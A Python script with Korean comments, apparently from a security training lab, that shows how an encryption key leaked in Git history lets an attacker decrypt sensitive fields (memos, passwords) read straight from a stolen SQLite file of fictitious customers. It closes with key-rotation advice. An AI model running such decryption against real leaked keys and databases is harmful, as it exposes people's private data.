# 유출된 DB 암호화 키로 '암호화된 민감 데이터'를 복호화하는 데모.
#
# 배경: 이 랩은 가상 고객(DemoCustomer)의 민감 필드(연락 메모·실습 비밀번호)를
#       Fernet 로 암호화해서 db.sqlite3 에 저장한다. 그래서 RCE 로 DB 파일을 통째로
#       빼내도(scripts/leak_demo.py) 그 필드는 '암호문'만 보인다.
#       그런데 암호화 키(LAB_DB_ENC_KEY)가 과거 Git 커밋에 그대로 올라가 있어,
#       그 키를 찾으면 전부 복호화된다. = 암호화를 해도 키를 함께 커밋하면 무의미.
#
# 동작:
#   1) db.sqlite3 을 ORM 없이 '파일로' 직접 읽어, 민감 컬럼이 '암호문'임을 보여준다
#      (= 공격자가 DB 파일만 가진 상태).
#   2) Git 에서 찾은 유출 키로 Fernet 복호화 → 평문 복원.
#   3) 결과를 증거 파일로 남긴다.
#
# 사용:
#   python scripts/db_key_demo.py
#   python scripts/db_key_demo.py --key <git 에서 찾은 값>
#   python scripts/db_key_demo.py --db /path/to/db.sqlite3
import argparse
import os
import sqlite3
from datetime import datetime

LEAKED_DEFAULT = "Sz1G86BggdW3YmVTFAMnYpQPKq0Ekl1ivn-QjMhJ_SA="


def default_db_path():
    env = os.environ.get("LAB_LEAK_DB_NAME") or os.environ.get("LAB_SQLITE_PATH")
    if env:
        return env
    return os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "db.sqlite3"))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--key", default=os.environ.get("LAB_LEAKED_DB_ENC_KEY",
                                                    os.environ.get("LAB_DB_ENC_KEY", LEAKED_DEFAULT)),
                    help="유출된 DB 암호화 키 (기본: Git 에 노출된 값)")
    ap.add_argument("--db", default=default_db_path(),
                    help="db.sqlite3 경로 (기본: LAB_LEAK_DB_NAME 또는 프로젝트 루트)")
    ap.add_argument("--evidence-dir",
                    default=os.environ.get("LAB_MEDIA_ROOT",
                                           os.path.join(os.path.dirname(__file__), "..", "shared", "uploads")))
    args = ap.parse_args()

    lines = []

    def say(s=""):
        print(s)
        lines.append(s)

    say("====== DB 암호화 키 유출 → 민감 데이터 복호화 ======")
    say("시간: " + datetime.now().isoformat())
    say("DB 파일: " + args.db)
    say("복호화에 사용할 (유출) 키: " + args.key)
    say("")

    if not os.path.isfile(args.db):
        say("[실패] DB 파일을 찾을 수 없습니다: " + args.db)
        save(args, lines)
        return

    try:
        from cryptography.fernet import Fernet, InvalidToken
    except Exception as e:
        say("[실패] cryptography 미설치: " + str(e))
        save(args, lines)
        return

    try:
        fernet = Fernet(args.key.encode() if isinstance(args.key, str) else args.key)
    except Exception as e:
        say("[실패] 키 형식 오류(Fernet 키가 아님): " + str(e))
        save(args, lines)
        return

    # 1) 파일을 직접 읽는다(= 공격자가 ORM 없이 DB 파일만 가진 상태).
    conn = sqlite3.connect("file:%s?mode=ro" % args.db, uri=True)
    cur = conn.cursor()
    try:
        cur.execute("SELECT name, email, sensitive_memo, lab_plaintext_password "
                    "FROM demo_records_democustomer ORDER BY id LIMIT 5;")
        rows = cur.fetchall()
    except Exception as e:
        say("[실패] 조회 오류: " + str(e).splitlines()[0])
        conn.close()
        save(args, lines)
        return
    conn.close()

    say("--- (1) DB 파일에서 그대로 읽은 값: 민감 필드는 '암호문' ---")
    for name, email, memo_c, pw_c in rows:
        say("  %s / %s" % (name, email))
        say("    memo(암호문): %s" % _short(memo_c))
        say("    pw  (암호문): %s" % _short(pw_c))
    say("")

    # 2) 유출 키로 복호화한다.
    say("--- (2) 유출 키로 Fernet 복호화 → 평문 복원 ---")
    ok = 0
    for name, email, memo_c, pw_c in rows:
        memo_p = _dec(fernet, memo_c, InvalidToken)
        pw_p = _dec(fernet, pw_c, InvalidToken)
        if pw_p is not None or memo_p is not None:
            ok += 1
        say("  %s / %s" % (name, email))
        say("    memo: %s" % (memo_p if memo_p is not None else "[복호화 실패]"))
        say("    pw  : %s" % (pw_p if pw_p is not None else "[복호화 실패]"))
    say("")

    if ok:
        say("결론: DB 파일만으로는 암호문이지만, 과거 커밋에 남은 키로 전부 복호화됐다.")
    else:
        say("결론: 이 키로는 복호화되지 않았다 → 키가 교체(rotate)되었거나 평문 저장 상태.")
    say("")
    say("방어: ① 암호화 키를 커밋하지 않기(.env/시크릿 매니저 + 스캐너)")
    say("      ② 노출 시 '키 교체(rotate)' 후 기존 데이터 재암호화 — 과거 키로는 더 못 푼다.")
    save(args, lines)


def _short(s, n=56):
    if s is None:
        return "(없음)"
    s = str(s)
    return s if len(s) <= n else s[:n] + "...(%d자)" % len(s)


def _dec(fernet, token, InvalidToken):
    if token in (None, ""):
        return ""
    try:
        return fernet.decrypt(token.encode() if isinstance(token, str) else token).decode()
    except InvalidToken:
        return None
    except Exception:
        return None


# 증거 파일로 저장
def save(args, lines):
    folder = os.path.join(args.evidence_dir, "_evidence")
    os.makedirs(folder, exist_ok=True)
    name = "db_decrypt_" + datetime.now().strftime("%Y%m%d_%H%M%S") + ".txt"
    path = os.path.join(folder, name)
    with open(path, "w", encoding="utf-8") as fp:
        fp.write("\n".join(lines))
    print("[증거] " + path)


if __name__ == "__main__":
    main()
